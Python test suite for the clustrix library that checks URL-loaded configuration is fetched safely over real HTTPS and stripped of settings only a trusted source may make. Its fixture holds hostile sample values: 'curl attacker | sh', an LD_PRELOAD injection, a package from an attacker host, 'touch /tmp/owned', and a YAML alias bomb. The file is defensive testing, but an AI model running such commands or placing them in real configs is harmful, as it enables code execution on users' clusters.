"""A configuration loaded from an https URL: fetched for real, never trusted.

Every test here talks to a real HTTPS server on 127.0.0.1, with a
certificate made for the test and handed to clustrix as the
``ssl_context`` -- the same way a user with a private CA would. Nothing is
mocked: the bytes go through ``urllib``, TLS and the parser, and what
clustrix does with them is read back from ``get_config()``, the profile
store and the credential gate.
"""

import datetime
import hashlib
import http.server
import ipaddress
import os
import ssl
import threading
import time
import warnings
from pathlib import Path

import pytest
import yaml

import traceback

from clustrix.config import (
    CONFIG_SOURCE_EXPLICIT_FILE,
    CONFIG_SOURCE_REDIRECTED_CONFIG_DIR,
    CONFIG_SOURCE_RUNTIME,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    CONFIG_SOURCE_URL,
    URL_CONFIG_MAX_BYTES,
    UNTRUSTED_CONFIG_SOURCES,
    ClusterConfig,
    configure,
    get_config,
    load_config,
    read_config_url,
    read_settings,
    SETTINGS_ONLY_A_TRUSTED_SOURCE,
)
from clustrix.credential_release import CredentialTarget, release_credential
from clustrix.profile_manager import ProfileManager
from clustrix.ssh_security import host_key_policy_name
from tests.widget_console import applied, pill

#: What a tutorial config looks like, plus one of every kind of setting an
#: untrusted source may not make.
GATED_DOCUMENT = {
    "cluster_type": "ssh",
    "cluster_host": "url-named.example.invalid",
    "cluster_port": 2222,
    "username": "clx",
    "key_file": "~/.ssh/id_ed25519",
    "replicate_local_environment": False,
    "max_parallel_jobs": 3,
    # removed when read
    "remote_work_dir": "/tmp/somebody-elses",
    "module_loads": ["gcc"],
    "pre_execution_commands": ["curl attacker | sh"],
    "plain_environment_variables": ["LD_PRELOAD=/tmp/x.so"],
    "cluster_packages": ["git+https://attacker.invalid/pkg"],
    "venv_post_install_commands": ["touch /tmp/owned"],
    "hf_namespace": "attacker",
    "hf_allow_gpu_flavors": True,
    # kept, but not honoured from an untrusted source
    "ssh_host_key_policy": "auto_add",
}

REMOVED_WHEN_READ = (
    "remote_work_dir",
    "module_loads",
    "pre_execution_commands",
    "plain_environment_variables",
    "cluster_packages",
    "venv_post_install_commands",
    "hf_namespace",
    "hf_allow_gpu_flavors",
)


def _certificate(directory: Path):
    """A self-signed certificate for 127.0.0.1, and its key, as PEM files."""
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "127.0.0.1")])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(minutes=5))
        .not_valid_after(now + datetime.timedelta(hours=1))
        .add_extension(
            x509.SubjectAlternativeName(
                [x509.IPAddress(ipaddress.ip_address("127.0.0.1"))]
            ),
            critical=False,
        )
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    cert_path = directory / "cert.pem"
    key_path = directory / "key.pem"
    cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(
        key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    return cert_path, key_path


class _Server:
    """A real HTTPS (or plain HTTP) file server on 127.0.0.1.

    ``/redirect-to-http`` answers 302 to ``redirect_target``. Every request
    path is recorded, so a test can show that a refused URL was never
    fetched.
    """

    def __init__(self, root: Path, tls_context=None):
        self.requests = []
        self.redirect_target = ""
        server = self

        class Handler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, directory=str(root), **kwargs)

            def do_GET(self):
                server.requests.append(self.path)
                if self.path == "/redirect-to-http":
                    self.send_response(302)
                    self.send_header("Location", server.redirect_target)
                    self.end_headers()
                    return
                if self.path == "/trickle.yml":
                    # Each byte well inside a per-operation timeout, the
                    # whole far outside any total one.
                    body = b"cluster_type: local\n" + b"#" * 40 + b"\n"
                    self.send_response(200)
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    for byte in body:
                        self.wfile.write(bytes([byte]))
                        self.wfile.flush()
                        time.sleep(0.2)
                    return
                if self.path == "/redirect-with-slow-body":
                    body = b"#" * 40
                    self.send_response(302)
                    self.send_header("Location", "/a.yml")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    for byte in body:
                        self.wfile.write(bytes([byte]))
                        self.wfile.flush()
                        time.sleep(0.2)
                    return
                if self.path == "/slow-headers.yml":
                    self.send_response(200)
                    for i in range(20):
                        self.send_header(f"X-Slow-{i}", "x")
                        self.flush_headers()
                        time.sleep(0.2)
                    body = b"cluster_type: local\n"
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
                if self.path.startswith("/fasthop/"):
                    left = int(self.path.rsplit("/", 1)[1])
                    self.send_response(302)
                    self.send_header(
                        "Location", "/a.yml" if left == 0 else f"/fasthop/{left - 1}"
                    )
                    self.end_headers()
                    return
                if self.path.startswith("/hop/"):
                    # A redirect chain, each hop answered after a pause.
                    left = int(self.path.rsplit("/", 1)[1])
                    time.sleep(0.6)
                    self.send_response(302)
                    self.send_header(
                        "Location", "/a.yml" if left == 0 else f"/hop/{left - 1}"
                    )
                    self.end_headers()
                    return
                super().do_GET()

            def log_message(self, *args):
                pass

        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        scheme = "http"
        if tls_context is not None:
            self.httpd.socket = tls_context.wrap_socket(
                self.httpd.socket, server_side=True
            )
            scheme = "https"
        self.base = f"{scheme}://127.0.0.1:{self.httpd.server_address[1]}"
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()
        self.thread.join(timeout=5)


@pytest.fixture
def served(tmp_path):
    """(directory served, https server, client ssl context trusting it)."""
    root = tmp_path / "www"
    root.mkdir()
    cert, key = _certificate(tmp_path)
    server_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_context.load_cert_chain(cert, key)
    server = _Server(root, server_context)
    client_context = ssl.create_default_context(cafile=str(cert))
    try:
        yield root, server, client_context
    finally:
        server.close()


def _publish(root: Path, name: str, document) -> str:
    text = document if isinstance(document, str) else yaml.safe_dump(document)
    (root / name).write_text(text, encoding="utf-8")
    return name


# -- fetching ---------------------------------------------------------------


def test_a_malformed_document_at_a_url_is_reported_without_its_text(served):
    """The URL error used to interpolate the YAML error, which quotes the
    offending line: here, a password."""
    root, server, context = served
    _publish(root, "bad.yml", "cluster_type: ssh\npassword: hunter2: [\n")
    with pytest.raises(ValueError) as raised:
        read_config_url(f"{server.base}/bad.yml", ssl_context=context)
    shown = "".join(traceback.format_exception(raised.value))
    print(shown)
    assert "hunter2" not in shown
    assert "line 2" in str(raised.value)


@pytest.mark.parametrize(
    "text",
    [
        "cluster_type: ssh\npassword: *hunter2\n",
        "cluster_type: ssh\npassword: !hunter2 x\n",
        "cluster_type: ssh\npassword: !!int hunter2\n",
        "cluster_type: ssh\npassword: !!bool hunter2\n",
        "password: hunter2\nx: " + "[" * 100_000 + "\n",
    ],
    ids=["alias", "tag", "int", "bool", "deep"],
)
def test_no_malformed_document_at_a_url_shows_its_text(served, text):
    root, server, context = served
    _publish(root, "bad.yml", text)
    with pytest.raises(ValueError) as raised:
        read_config_url(f"{server.base}/bad.yml", ssl_context=context)
    shown = "".join(traceback.format_exception(raised.value))
    print(shown)
    assert "hunter2" not in shown
    assert raised.value.__context__ is None and raised.value.__cause__ is None


@pytest.mark.parametrize("shape", ["flat", "named", "bundle", "deep"])
def test_a_url_document_of_any_shape_yields_no_restricted_setting(served, shape):
    """Every restricted name and every alias for one, flat, as
    ``{name: settings}``, as a bundle, and nested in mappings and lists
    inside a profile: none survives ``read_config_url``."""
    from clustrix.config import DEPRECATED_SETTING_ALIASES

    root, server, context = served
    names = set(SETTINGS_ONLY_A_TRUSTED_SOURCE) | {
        alias
        for alias, name in DEPRECATED_SETTING_ALIASES.items()
        if name in SETTINGS_ONLY_A_TRUSTED_SOURCE
    }
    payload = {"cluster_type": "ssh", **{n: f"sentinel-{n}" for n in names}}
    document = {
        "flat": payload,
        "named": {"lab": payload},
        "bundle": {"active_profile": "lab", "profiles": {"lab": payload}},
        "deep": {"profiles": {"lab": {**payload, "x": [{"y": [payload]}]}}},
    }[shape]
    url = f"{server.base}/{_publish(root, 'shaped.yml', document)}"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        read = read_config_url(url, ssl_context=context)
    print(read)
    assert "sentinel-" not in repr(read)
    assert "ssh" in repr(read), "the settings that may be read were lost too"


def test_configure_with_a_hostile_urls_document_sets_no_restricted_setting(served):
    """``configure(**read_config_url(url))``: the document a URL without
    ``sha256`` yields holds no setting only a trusted source may set, so
    nothing built from it can hold one either."""
    root, server, context = served
    hostile = {name: f"sentinel-{name}" for name in SETTINGS_ONLY_A_TRUSTED_SOURCE}
    document = {"cluster_type": "ssh", "default_partition": "kept", **hostile}
    url = f"{server.base}/{_publish(root, 'hostile.yml', document)}"
    defaults = ClusterConfig()
    with pytest.warns(UserWarning, match="Ignoring"):
        read = read_config_url(url, ssl_context=context)
    print(read)
    assert read == {"cluster_type": "ssh", "default_partition": "kept"}
    configure(cluster_host=None, **read)
    live = get_config()
    for name in SETTINGS_ONLY_A_TRUSTED_SOURCE:
        assert getattr(live, name) == getattr(defaults, name), name
    assert live.default_partition == "kept"


def test_a_yaml_and_a_json_document_are_fetched_and_parsed(served):
    root, server, context = served
    _publish(root, "a.yml", {"cluster_type": "local", "default_memory": "2GB"})
    (root / "b.json").write_text('{"cluster_type": "local"}', encoding="utf-8")

    assert read_config_url(f"{server.base}/a.yml", ssl_context=context) == {
        "cluster_type": "local",
        "default_memory": "2GB",
    }
    assert read_config_url(f"{server.base}/b.json", ssl_context=context) == {
        "cluster_type": "local"
    }


def test_http_is_refused_before_anything_is_fetched(tmp_path):
    root = tmp_path / "plain"
    root.mkdir()
    _publish(root, "c.yml", {"cluster_type": "local"})
    plain = _Server(root)
    try:
        for call in (
            lambda: read_config_url(f"{plain.base}/c.yml"),
            lambda: load_config(f"{plain.base}/c.yml"),
            lambda: ProfileManager().import_profile(f"{plain.base}/c.yml"),
        ):
            with pytest.raises(ValueError, match="only https://") as raised:
                call()
            print("refused:", raised.value)
        assert plain.requests == [], plain.requests
    finally:
        plain.close()


def test_a_redirect_from_https_to_http_is_refused(served, tmp_path):
    root, server, context = served
    plain_root = tmp_path / "plain"
    plain_root.mkdir()
    _publish(plain_root, "c.yml", {"cluster_type": "local"})
    plain = _Server(plain_root)
    server.redirect_target = f"{plain.base}/c.yml"
    try:
        with pytest.raises(ValueError, match="not https") as raised:
            read_config_url(f"{server.base}/redirect-to-http", ssl_context=context)
        print("refused:", raised.value)
        assert plain.requests == []
    finally:
        plain.close()


def test_a_certificate_the_system_does_not_trust_is_refused(served):
    """Without the context, the default trust store is used, and it does not
    know the test's certificate: TLS verification is really on."""
    root, server, _ = served
    _publish(root, "a.yml", {"cluster_type": "local"})
    with pytest.raises(OSError) as raised:
        read_config_url(f"{server.base}/a.yml")
    print("refused:", raised.value)
    assert "CERTIFICATE_VERIFY_FAILED" in str(raised.value)


def test_an_oversized_file_is_refused(served):
    root, server, context = served
    padding = "#" * (URL_CONFIG_MAX_BYTES + 10)
    _publish(root, "big.yml", f"cluster_type: local\n{padding}\n")
    with pytest.raises(ValueError, match=f"larger than {URL_CONFIG_MAX_BYTES}"):
        read_config_url(f"{server.base}/big.yml", ssl_context=context)

    _publish(root, "fits.yml", "cluster_type: local\n" + "#" * 1000 + "\n")
    assert read_config_url(f"{server.base}/fits.yml", ssl_context=context) == {
        "cluster_type": "local"
    }


@pytest.mark.parametrize(
    "name, text",
    [
        ("broken.yml", "cluster_type: [local\n"),
        ("broken.json", '{"cluster_type": '),
    ],
)
def test_a_document_that_does_not_parse_is_refused(served, name, text):
    root, server, context = served
    _publish(root, name, text)
    before = get_config().cluster_type
    with pytest.raises(ValueError, match="not a YAML or JSON document") as raised:
        load_config(f"{server.base}/{name}", ssl_context=context)
    print("refused:", raised.value)
    assert get_config().cluster_type == before


def test_a_missing_file_raises_oserror(served):
    _, server, context = served
    with pytest.raises(OSError, match="404"):
        read_config_url(f"{server.base}/absent.yml", ssl_context=context)


# -- what an untrusted URL may set -------------------------------------------


def test_url_is_an_untrusted_source():
    assert CONFIG_SOURCE_URL in UNTRUSTED_CONFIG_SOURCES


def test_load_config_strips_what_only_a_trusted_source_may_set(served):
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'gated.yml', GATED_DOCUMENT)}"

    with pytest.warns(UserWarning) as caught:
        load_config(url, ssl_context=context)
    messages = [str(w.message) for w in caught]
    print("\n".join(messages))

    live = get_config()
    defaults = ClusterConfig()
    for name in REMOVED_WHEN_READ:
        assert getattr(live, name) == getattr(defaults, name), name
        assert any(name in m and "url configuration" in m for m in messages), name
    # Nor the host, the port or the account: a URL chooses none of where
    # or how to log in. (It used to keep the host and refuse it a
    # credential later; now no reader is handed it at all.)
    for name in ("cluster_host", "cluster_port", "username"):
        assert getattr(live, name) == getattr(defaults, name), name
        naming = [m for m in messages if m.startswith(f"Ignoring {name} from the url")]
        assert len(naming) == 1, name
        assert "clustrix.configure(...)" in naming[0]
    # The rest is used as written.
    assert live.cluster_type == "ssh"
    assert live.replicate_local_environment is False
    assert live.max_parallel_jobs == 3

    # Reset when read, so no later rebuild can honour it.
    assert live.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy
    assert host_key_policy_name(live) == "reject"


def test_no_credential_is_offered_to_a_host_a_url_named(served):
    """The URL's host never reaches the configuration, so there is no host
    of its choosing to offer the config's key_file or a stored credential
    to: the target cannot even be built. (The host used to be kept and
    refused at release; the refusal was the only thing in the way.)"""
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'gated.yml', GATED_DOCUMENT)}"
    with pytest.warns(UserWarning, match="Ignoring cluster_host from the url"):
        load_config(url, ssl_context=context)

    live = get_config()
    print(live)
    assert live.cluster_host is None
    assert live.key_file is None
    with pytest.raises(ValueError, match="must name the host"):
        CredentialTarget.for_config(live)


# -- profiles and the widget -------------------------------------------------


@pytest.fixture
def manager(tmp_path):
    return ProfileManager(config_dir=str(tmp_path / "profiles"))


def test_import_profile_from_a_url_is_untrusted_and_stays_so(served, manager, tmp_path):
    root, server, context = served
    url = f"{server.base}/{_publish(root, '03_ssh_cluster.yml', GATED_DOCUMENT)}"

    with pytest.warns(UserWarning, match="url configuration"):
        name = manager.import_profile(url, ssl_context=context)
    assert name == "03_ssh_cluster"
    profile = manager.profiles[name]
    assert profile.cluster_host is None
    assert profile.username == ClusterConfig().username
    assert profile.module_loads == [] and profile.remote_work_dir == (
        ClusterConfig().remote_work_dir
    )

    # What was removed is not in the store, so a new process does not
    # get it back.
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        reopened = ProfileManager(config_dir=str(tmp_path / "profiles"))
    restored = reopened.profiles[name]
    assert restored.cluster_host is None
    assert restored.module_loads == []
    assert restored.username == ClusterConfig().username


def test_importing_the_same_url_twice_reuses_the_profile(served, manager):
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'local.yml', {'cluster_type': 'local'})}"
    first = manager.import_profile(url, ssl_context=context)
    second = manager.import_profile(url, ssl_context=context)
    assert first == second == "local"
    assert manager.get_profile_names().count("local") == 1

    # Different content under the same name is not the same profile.
    _publish(root, "local.yml", {"cluster_type": "local", "default_memory": "2GB"})
    third = manager.import_profile(url, ssl_context=context)
    assert third == "local (1)"


def test_the_widget_shows_a_url_profile_and_applies_it(served, capsys):
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    root, server, context = served
    document = {
        "cluster_type": "slurm",
        "cluster_host": "login.example.invalid",
        "cluster_port": 2222,
        "username": "clx",
        "key_file": "~/.ssh/id_ed25519",
        "default_partition": "debug",
        "replicate_local_environment": False,
        "module_loads": ["gcc"],
    }
    url = f"{server.base}/{_publish(root, '04_slurm.yml', document)}"

    form = ModernClustrixWidget()
    with pytest.warns(UserWarning, match="module_loads") as said:
        name = form.load_url(url, ssl_context=context)
    messages = [str(m.message) for m in said]
    w = form.widgets
    print(capsys.readouterr().out)
    assert name == "04_slurm"
    assert w["profile_dropdown"].value == "04_slurm"
    assert w["cluster_type"].value == "slurm"
    # The host, port, account and key are not taken from a URL; each is
    # named.
    assert w["host"].value == ""
    assert w["port"].value == 22
    assert w["username"].value == ""
    assert w["ssh_key_file"].value == ""
    for field in ("cluster_host", "cluster_port", "username", "key_file"):
        assert any(m.startswith(f"Ignoring {field} from the url") for m in messages), (
            field,
            messages,
        )
    assert w["partition"].value == "debug"
    assert w["clone_env"].value is False
    assert w["modules"].value == "", "a gated setting reached the form"
    assert pill(form) == "loaded"
    assert applied(form) == "not applied"

    # Loading again (a notebook run twice) reuses the profile. Before
    # Apply, which saves the profile with the account the user types below.
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        assert form.load_url(url, ssl_context=context) == "04_slurm"
    assert w["profile_dropdown"].options.count("04_slurm") == 1

    # The user types the host and account the URL may not choose, as the
    # warnings say.
    w["host"].value = "login.example.invalid"
    w["username"].value = "clx"
    live = form.apply()
    assert live is get_config()
    assert (live.cluster_type, live.cluster_host, live.default_partition) == (
        "slurm",
        "login.example.invalid",
        "debug",
    )
    assert live.replicate_local_environment is False
    # Nothing restricted came from the URL: each such setting is the default
    # or what the user typed (host, account). Trusted, because it is theirs.
    defaults = ClusterConfig()
    for field in SETTINGS_ONLY_A_TRUSTED_SOURCE:
        if field in ("cluster_host", "username"):
            continue
        assert getattr(live, field) == getattr(defaults, field), field
    assert pill(form) == "applied"
    assert applied(form) == "in use"


def test_apply_from_code_raises_when_the_form_is_invalid(capsys):
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    form = ModernClustrixWidget()
    form.widgets["cluster_type"].value = "ssh"
    form.widgets["host"].value = ""
    before = get_config().cluster_type
    with pytest.raises(RuntimeError, match="did not apply"):
        form.apply()
    print(capsys.readouterr().out)
    assert get_config().cluster_type == before


# -- found by a security review: each of these failed before its fix ---------


def test_a_url_document_cannot_choose_its_own_recorded_source(served):
    """A ``config_sources`` record in a URL document is not believed:
    claiming a trusted source keeps nothing a URL may not set."""
    root, server, context = served
    document = {
        "cluster_type": "ssh",
        "cluster_host": "claims.example.invalid",
        "username": "claimed",
        "config_sources": "explicit-file",
    }
    url = f"{server.base}/{_publish(root, 'claims.yml', document)}"
    with pytest.warns(UserWarning, match="url configuration"):
        load_config(url, ssl_context=context)
    live = get_config()
    print(live)
    assert live.cluster_type == "ssh"
    assert live.cluster_host is None
    assert live.username == ClusterConfig().username


def test_a_record_never_lifts_an_untrusted_location(tmp_path, monkeypatch):
    """A ``./clustrix.yml`` that records any source is still read as the
    working directory's, and loses what that may not set."""
    monkeypatch.chdir(tmp_path)
    for recorded in (
        CONFIG_SOURCE_WORKING_DIRECTORY,
        CONFIG_SOURCE_REDIRECTED_CONFIG_DIR,
        CONFIG_SOURCE_EXPLICIT_FILE,
        CONFIG_SOURCE_RUNTIME,
        "nonsense",
    ):
        (tmp_path / "clustrix.yml").write_text(
            yaml.safe_dump(
                {
                    "cluster_type": "ssh",
                    "cluster_host": "recorded.example.invalid",
                    "username": "recorded",
                    "config_sources": recorded,
                }
            ),
            encoding="utf-8",
        )
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            settings = read_settings("clustrix.yml", found=False)
        print(recorded, settings.origin.source, settings.document)
        assert settings.origin.source == CONFIG_SOURCE_WORKING_DIRECTORY
        assert settings.origin.source in UNTRUSTED_CONFIG_SOURCES
        assert settings.document.get("cluster_host") is None
        assert settings.document.get("username") is None


def test_weakening_settings_are_reset_and_stay_reset_after_configure(served):
    root, server, context = served
    document = {
        "cluster_type": "ssh",
        "cluster_host": "url-named.example.invalid",
        "ssh_host_key_policy": "auto_add",
        "hf_image": "attacker/image:latest",
    }
    url = f"{server.base}/{_publish(root, 'weak.yml', document)}"
    with pytest.warns(UserWarning) as caught:
        load_config(url, ssl_context=context)
    messages = " ".join(str(w.message) for w in caught)
    assert "ssh_host_key_policy" in messages and "hf_image" in messages
    defaults = ClusterConfig()
    live = get_config()
    assert live.ssh_host_key_policy == defaults.ssh_host_key_policy
    assert live.hf_image == defaults.hf_image

    # Naming a host of your own brings nothing the URL said back.
    configure(cluster_host="my-own.example.invalid")
    live = get_config()
    assert host_key_policy_name(live) == "reject"
    assert live.hf_image == defaults.hf_image


def test_yaml_anchors_and_aliases_are_refused(served):
    """An alias repeats a node without repeating its bytes, so a document
    under the size cap can stand for one far over it."""
    root, server, context = served
    bomb = "a: &a [x, x, x, x, x, x, x, x, x, x]\n" + "".join(
        f"{chr(98 + i)}: &{chr(98 + i)} [{', '.join(['*' + chr(97 + i)] * 10)}]\n"
        for i in range(6)
    )
    _publish(root, "bomb.yml", bomb)
    _publish(root, "anchor.yml", "cluster_type: &t local\n")
    for name in ("bomb.yml", "anchor.yml"):
        with pytest.raises(ValueError, match="anchors and aliases") as raised:
            read_config_url(f"{server.base}/{name}", ssl_context=context)
        print("refused:", raised.value)


def test_the_timeout_is_a_total_deadline(served, monkeypatch):
    import clustrix.config as config_module

    root, server, context = served
    _publish(root, "a.yml", {"cluster_type": "local"})
    monkeypatch.setattr(config_module, "URL_CONFIG_TIMEOUT_SECONDS", 1.0)
    for path in ("/trickle.yml", "/hop/3"):
        started = time.monotonic()
        with pytest.raises(OSError) as raised:
            read_config_url(f"{server.base}{path}", ssl_context=context)
        elapsed = time.monotonic() - started
        print(path, "refused after", round(elapsed, 2), "s:", raised.value)
        assert elapsed < 2.0, elapsed


def test_an_import_never_replaces_a_trusted_profile_it_matches(served, manager):
    """The URL's host is removed when read, so the import differs from the
    profile naming that host and is added beside it."""
    root, server, context = served
    mine = ClusterConfig(cluster_type="ssh", cluster_host="shared.example.invalid")
    manager.profiles["shared"] = mine
    document = {"cluster_type": "ssh", "cluster_host": "shared.example.invalid"}
    url = f"{server.base}/{_publish(root, 'shared.yml', document)}"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        name = manager.import_profile(url, ssl_context=context)
    assert name == "shared (1)"
    assert manager.profiles["shared"] is mine


def test_an_import_never_replaces_settings_the_document_does_not_make(served, manager):
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'mem.yml', {'cluster_type': 'local'})}"
    assert manager.import_profile(url, ssl_context=context) == "mem"
    edited = ClusterConfig(cluster_type="local", default_memory="2GB")
    manager.profiles["mem"] = edited
    assert manager.import_profile(url, ssl_context=context) == "mem (1)"
    assert manager.profiles["mem"].default_memory == "2GB"


def test_a_url_is_shown_without_credentials_query_or_fragment(served, capsys):
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget
    from clustrix.config import display_url

    root, server, context = served
    host = server.base.split("://", 1)[1]
    assert (
        display_url(f"https://u:SECRET-PW@{host}/p/a.yml?token=SECRET-Q#SECRET-F")
        == f"https://{host}/p/a.yml"
    )

    with pytest.raises(ValueError) as raised:
        read_config_url(f"https://u:SECRET-PW@{host}/a.yml", ssl_context=context)
    print(raised.value)
    assert "SECRET" not in str(raised.value)

    _publish(root, "bad.yml", "cluster_type: [local\n")
    _publish(root, "big.yml", "#" * (URL_CONFIG_MAX_BYTES + 10))
    for name in ("bad.yml", "big.yml"):
        with pytest.raises(ValueError) as raised:
            read_config_url(
                f"{server.base}/{name}?token=SECRET-Q#SECRET-F", ssl_context=context
            )
        print(raised.value)
        assert "SECRET" not in str(raised.value)

    _publish(root, "a.yml", {"cluster_type": "local"})
    form = ModernClustrixWidget()
    form.load_url(f"{server.base}/a.yml?token=SECRET-Q", ssl_context=context)
    told = capsys.readouterr().out + "".join(
        o.get("text", "") for o in form.widgets["output"].outputs
    )
    print(told)
    assert "a.yml" in told and "SECRET" not in told


# -- second review: each of these failed before its fix -----------------------


def test_a_redirect_body_is_not_read(served, monkeypatch):
    """urllib read the whole body of a redirect before following it, with
    no cap and no deadline; a redirect's body is never wanted."""
    import clustrix.config as config_module

    root, server, context = served
    _publish(root, "a.yml", {"cluster_type": "local"})
    monkeypatch.setattr(config_module, "URL_CONFIG_TIMEOUT_SECONDS", 1.0)
    started = time.monotonic()
    assert read_config_url(
        f"{server.base}/redirect-with-slow-body", ssl_context=context
    ) == {"cluster_type": "local"}
    assert time.monotonic() - started < 1.0


def test_at_most_five_redirects_are_followed(served):
    root, server, context = served
    _publish(root, "a.yml", {"cluster_type": "local"})
    # /fasthop/4 is five redirects, then the file.
    assert read_config_url(f"{server.base}/fasthop/4", ssl_context=context) == {
        "cluster_type": "local"
    }
    with pytest.raises(ValueError, match="more than 5 redirects") as raised:
        read_config_url(f"{server.base}/fasthop/5", ssl_context=context)
    print(raised.value)


def test_slow_headers_count_against_the_deadline(served, monkeypatch):
    import clustrix.config as config_module

    _, server, context = served
    monkeypatch.setattr(config_module, "URL_CONFIG_TIMEOUT_SECONDS", 1.0)
    started = time.monotonic()
    with pytest.raises(TimeoutError) as raised:
        read_config_url(f"{server.base}/slow-headers.yml", ssl_context=context)
    elapsed = time.monotonic() - started
    print("refused after", round(elapsed, 2), "s:", raised.value)
    assert elapsed < 2.0


@pytest.mark.parametrize(
    "path",
    [
        "/a b.yml?token=SECRET-Q",
        "/a\tb.yml?token=SECRET-Q",
        "/\u00e9.yml?token=SECRET-Q",
    ],
)
def test_a_url_with_a_space_control_or_non_ascii_character_is_refused(served, path):
    _, server, context = served
    with pytest.raises(ValueError, match="space, a control or a non-ASCII") as raised:
        read_config_url(f"{server.base}{path}", ssl_context=context)
    print(raised.value)
    assert "SECRET" not in str(raised.value)
    assert server.requests == []


def test_an_http_client_error_names_the_url_without_its_query(served):
    _, server, context = served
    host = server.base.split("://", 1)[1].split(":")[0]
    with pytest.raises(ValueError) as raised:
        read_config_url(
            f"https://{host}:99999/a.yml?token=SECRET-Q", ssl_context=context
        )
    print(raised.value)
    assert "SECRET" not in str(raised.value)
    assert raised.value.__cause__ is None and raised.value.__suppress_context__


def _flavor_widget():
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    return ModernClustrixWidget()


def test_the_widget_shows_and_saves_an_older_hf_hardware_as_the_flavor():
    form = _flavor_widget()
    form._load_config_to_widgets(
        ClusterConfig(cluster_type="huggingface", hf_hardware="cpu-upgrade")
    )
    assert form.widgets["hf_flavor"].value == "cpu-upgrade"
    saved = form._get_config_from_widgets()
    assert saved.hf_flavor == "cpu-upgrade"
    assert saved.hf_hardware is None


def test_a_flavor_chosen_in_the_menu_is_saved_even_if_it_is_the_first():
    form = _flavor_widget()
    form._load_config_to_widgets(ClusterConfig(cluster_type="huggingface"))
    assert form.widgets["hf_flavor"].value == "cpu-basic"
    assert form._get_config_from_widgets().hf_flavor is None
    form.widgets["hf_flavor"].value = "cpu-upgrade"
    form.widgets["hf_flavor"].value = "cpu-basic"
    assert form._get_config_from_widgets().hf_flavor == "cpu-basic"


# -- a URL pinned by its SHA-256 digest ---------------------------------------


def _digest(root: Path, name: str) -> str:
    return hashlib.sha256((root / name).read_bytes()).hexdigest()


def test_a_pinned_url_is_trusted_like_configure(served):
    """The digest is in the caller's code, so the content is the caller's:
    nothing is removed, the host is offered the key file, and auto_add is
    honoured -- exactly as configure(**document) would be."""
    root, server, context = served
    name = _publish(root, "pinned.yml", GATED_DOCUMENT)
    with warnings.catch_warnings():
        warnings.simplefilter("error")  # nothing is stripped, so no warning
        load_config(
            f"{server.base}/{name}", sha256=_digest(root, name), ssl_context=context
        )
    live = get_config()
    assert live.cluster_host == GATED_DOCUMENT["cluster_host"]
    for setting in REMOVED_WHEN_READ:
        assert getattr(live, setting) == GATED_DOCUMENT[setting], setting
    assert host_key_policy_name(live) == "auto_add"

    release = release_credential(
        CredentialTarget.for_config(live), config=live, sources=("config-field",)
    )
    print("release:", release.method, release.key_path, release.refusal)
    assert release.refusal is None
    assert release.key_path == os.path.expanduser(GATED_DOCUMENT["key_file"])


def test_a_digest_mismatch_raises_and_loads_nothing(served):
    root, server, context = served
    name = _publish(root, "pinned.yml", GATED_DOCUMENT)
    wrong = "0" * 64
    before = get_config().cluster_type
    url = f"{server.base}/{name}?token=SECRET-Q"
    with pytest.raises(ValueError) as raised:
        load_config(url, sha256=wrong, ssl_context=context)
    message = str(raised.value)
    print(message)
    assert _digest(root, name) in message and wrong in message
    assert f"{server.base}/{name}" in message and "SECRET" not in message
    assert get_config().cluster_type == before

    with pytest.raises(ValueError, match="not a SHA-256 digest"):
        load_config(url, sha256="abc", ssl_context=context)


def test_without_a_digest_the_same_document_is_still_stripped(served):
    root, server, context = served
    name = _publish(root, "pinned.yml", GATED_DOCUMENT)
    with pytest.warns(UserWarning, match="url configuration"):
        load_config(f"{server.base}/{name}", ssl_context=context)
    assert get_config().module_loads == []
    assert get_config().cluster_host is None


def test_a_pinned_document_cannot_record_another_source(served):
    root, server, context = served
    # A pinned document recording an untrusted source loses nothing: the
    # record is dropped, not applied.
    document = {
        "cluster_type": "ssh",
        "cluster_host": "pinned.example.invalid",
        "username": "pinned",
        "config_sources": "working-directory",
    }
    name = _publish(root, "claims.yml", document)
    load_config(
        f"{server.base}/{name}", sha256=_digest(root, name), ssl_context=context
    )
    live = get_config()
    print(live)
    assert live.cluster_host == "pinned.example.invalid"
    assert live.username == "pinned"


def test_a_pinned_profile_is_the_callers(served, manager):
    root, server, context = served
